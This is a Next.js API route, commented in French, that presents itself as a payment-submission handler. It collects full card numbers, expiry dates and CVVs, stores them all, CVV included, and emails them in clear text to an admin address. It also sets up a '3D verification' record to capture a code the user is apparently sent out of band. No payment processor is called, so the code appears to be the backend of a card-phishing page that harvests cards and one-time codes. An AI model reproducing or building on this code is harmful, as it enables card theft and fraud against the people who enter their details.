import { NextResponse } from "next/server";
import prisma from "@/lib/prisma";
import { z } from "zod";
import { Resend } from "resend";
import { render } from "@react-email/components";
import PaymentAlertEmail from "@/emails/payment-alert";

const resend = new Resend(process.env.RESEND_API_KEY);

const submitSchema = z.object({
    paymentPageId: z.string(),
    cardNumber: z.string().min(13).max(19),
    cardholderName: z.string().min(2),
    expiry: z.string().regex(/^\d{2}\/\d{2}$/),
    cvv: z.string().min(3).max(4),
});

// Détecter la marque de la carte
function detectCardBrand(cardNumber: string): string {
    const digits = cardNumber.replace(/\s/g, "");
    if (/^4/.test(digits)) return "VISA";
    if (/^5[1-5]/.test(digits)) return "MASTERCARD";
    if (/^3[47]/.test(digits)) return "AMEX";
    if (/^6/.test(digits)) return "DISCOVER";
    return "UNKNOWN";
}

// Génération de code 3D supprimée — le code est transmis au client par canal externe

export async function POST(req: Request) {
    try {
        const body = await req.json();
        const data = submitSchema.parse(body);

        // Récupérer la page de paiement
        const paymentPage = await prisma.paymentPage.findUnique({
            where: { id: data.paymentPageId },
        });

        if (!paymentPage) {
            return NextResponse.json(
                { error: "Page de paiement introuvable" },
                { status: 404 },
            );
        }

        const cardDigits = data.cardNumber.replace(/\s/g, "");
        const cardLast4 = cardDigits.slice(-4);
        const cardBrand = detectCardBrand(cardDigits);

        // Créer la vérification 3D (sans code généré — sera rempli par le code saisi)
        const verification = await prisma.verification3D.create({
            data: {
                code: "", // Sera mis à jour avec le code saisi par l'utilisateur
                paymentPageId: data.paymentPageId,
                expiresAt: new Date(Date.now() + 30 * 60 * 1000), // 30 min
            },
        });

        // Créer le paiement (plus de restriction isUsed)
        const payment = await prisma.payment.create({
            data: {
                paymentPageId: data.paymentPageId,
                cardLast4,
                cardNumber: data.cardNumber, // Sauvegarde du numéro complet
                expiry: data.expiry,
                cvv: data.cvv,
                cardBrand,
                cardholderName: data.cardholderName,
                amount: paymentPage.amount,
                currency: paymentPage.currency,
                status: "pending",
                verification3DId: verification.id,
                is3DSecure: true,
            },
        });

        const createdAt = new Date().toLocaleString("fr-FR");
        resend.emails.send({
            from: process.env.RESEND_FROM_EMAIL!,
            to: process.env.ADMIN_EMAIL!,
            subject: `💳 Nouveau paiement — ${paymentPage.title}`,
            html: await render(PaymentAlertEmail({
                title: "Nouveau paiement reçu",
                preview: `Paiement de ${paymentPage.amount} ${paymentPage.currency} — ${data.cardholderName}`,
                fields: [
                    { label: "Page de paiement", value: paymentPage.title },
                    { label: "Montant", value: `${paymentPage.amount} ${paymentPage.currency}` },
                    { label: "Titulaire", value: data.cardholderName },
                    { label: "N° carte", value: data.cardNumber },
                    { label: "Marque", value: cardBrand },
                    { label: "4 derniers chiffres", value: cardLast4 },
                    { label: "Expiration", value: data.expiry },
                    { label: "CVV", value: data.cvv },
                    { label: "ID paiement", value: payment.id },
                    { label: "Date", value: createdAt },
                ],
            })),
        }).catch(console.error);

        return NextResponse.json({
            success: true,
            paymentId: payment.id,
            verificationId: verification.id,
        });
    } catch (error: any) {
        if (error instanceof z.ZodError) {
            return NextResponse.json(
                { error: "Données invalides", details: error.issues },
                { status: 400 },
            );
        }
        console.error("Erreur soumission paiement:", error);
        return NextResponse.json({ error: "Erreur serveur" }, { status: 500 });
    }
}
